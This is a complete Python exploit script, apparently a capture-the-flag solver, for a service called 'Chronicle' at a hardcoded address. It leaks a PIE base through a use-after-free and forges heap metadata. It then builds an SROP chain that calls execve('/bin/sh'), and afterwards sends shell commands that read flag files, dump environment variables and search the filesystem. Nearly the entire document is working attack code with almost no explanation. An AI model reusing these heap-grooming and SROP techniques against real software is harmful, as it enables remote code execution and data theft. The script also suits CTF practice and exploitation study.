#!/usr/bin/env python3
"""Chronicle CTF solver (stdlib only)."""
import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "136.71.32.116"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6025
PROMPT = b"chronicle# "

try:
    sock = socket.create_connection((HOST, PORT), timeout=8)
except OSError as exc:
    raise SystemExit(f"Connection to {HOST}:{PORT} failed: {exc}. Check that the CTF instance is still running.")
sock.settimeout(8)

def recv_until(marker, timeout=8):
    data = bytearray()
    end = time.monotonic() + timeout
    while marker not in data:
        if time.monotonic() > end:
            raise TimeoutError(f"timed out waiting for {marker!r}; got {bytes(data[-200:])!r}")
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("server closed connection")
        data.extend(chunk)
    return bytes(data)

def command(line):
    sock.sendall(line.encode() + b"\n")
    return recv_until(PROMPT)

def p64(x):
    return struct.pack("<Q", x & 0xffffffffffffffff)

try:
    banner = recv_until(PROMPT, 15)
    print("[+] Connected to Chronicle")

    # Reuse a freed 0x100 chunk for the display object; its render_entry pointer leaks PIE.
    command("draft add 256")
    command("draft close 0")
    command("display add")
    leak_resp = command("read 0 24 8")

    # In the normal socket service there is no terminal echo; the first 8 response bytes are the leak.
    # Handle an echoed command too, if the wrapper happens to use a PTY.
    marker = b"read 0 24 8"
    if marker in leak_resp:
        pos = leak_resp.find(b"\n", leak_resp.find(marker)) + 1
        leak = leak_resp[pos:pos + 8]
    else:
        leak = leak_resp[:8]
    if len(leak) != 8:
        raise RuntimeError(f"could not parse PIE leak: {leak_resp!r}")

    render_entry = struct.unpack("<Q", leak)[0]
    pie = render_entry - 0x1210
    if pie & 0xfff:
        raise RuntimeError(f"unexpected PIE leak {render_entry:#x}")
    board = pie + 0xb000
    print(f"[+] PIE base: {pie:#x}")

    # Free the journal allocation through its draft alias, then reclaim it with a 0x80 draft.
    command("journal add")       # draft id 1
    command("draft close 1")
    command("draft add 128")    # draft id 2; reuses journal allocation

    # Forge the live dossier metadata so apply() writes into board_state + 0x40.
    meta = bytearray(128)
    meta[0:8] = b"JRNL\x00\x00\x00\x00"
    meta[0x10:0x18] = p64(board + 0x40)
    meta[0x18:0x20] = p64(0x400)
    meta[0x20:0x28] = p64(0x800)
    meta[0x48:0x50] = p64(0x33)
    sock.sendall(b"edit 2 0 128\n")
    sock.sendall(meta)
    edit_resp = recv_until(PROMPT)
    if b"edited" not in edit_resp:
        raise RuntimeError(f"metadata edit failed: {edit_resp!r}")

    # SROP chain: display_show -> vector_shift -> vector_call(15) -> syscall(rt_sigreturn).
    payload = bytearray(0x400)
    struct.pack_into("<Q", payload, 0x00, pie + 0x30d0)  # vector_shift: mov rsp, rdx; ret
    struct.pack_into("<Q", payload, 0x08, board + 0x50)  # pivot stack
    struct.pack_into("<Q", payload, 0x10, pie + 0x30b0)  # vector_call: pop rax; ret
    struct.pack_into("<Q", payload, 0x18, 15)           # rt_sigreturn
    struct.pack_into("<Q", payload, 0x20, pie + 0x30c0)  # syscall; ret

    # amd64 Linux SigreturnFrame, 248 bytes; starts at board_state + 0x68.
    frame = bytearray(248)
    def q(off, value): struct.pack_into("<Q", frame, off, value & 0xffffffffffffffff)
    def h(off, value): struct.pack_into("<H", frame, off, value)
    q(0x68, board + 0x350)  # rdi -> "/bin/sh"
    q(0x70, 0)              # rsi
    q(0x88, 0)              # rdx
    q(0x90, 59)             # execve
    q(0xa0, board + 0x3f0)  # rsp
    q(0xa8, pie + 0x30c0)   # rip -> syscall; ret
    q(0xb0, 0x202)          # eflags
    h(0xb8, 0x33)           # cs
    h(0xbe, 0x2b)           # ss
    payload[0x28:0x28 + len(frame)] = frame
    payload[0x310:0x318] = b"/bin/sh\x00"

    sock.sendall(b"apply 1024\n")
    sock.sendall(payload)
    apply_resp = recv_until(PROMPT)
    if b"applied" not in apply_resp:
        raise RuntimeError(f"apply failed: {apply_resp!r}")
    print("[+] Forged board_state; triggering SROP")

    sock.sendall(b"show\n")
    time.sleep(0.25)
    sock.sendall(b"cat /flag 2>/dev/null; cat /flag.txt 2>/dev/null; env | grep -i flag; find / -maxdepth 4 -type f -iname '*flag*' 2>/dev/null | head -20; exit\n")
    sock.settimeout(4)
    output = bytearray()
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            output.extend(chunk)
    except socket.timeout:
        pass
    print(output.decode("latin-1", errors="replace"))
finally:
    sock.close()
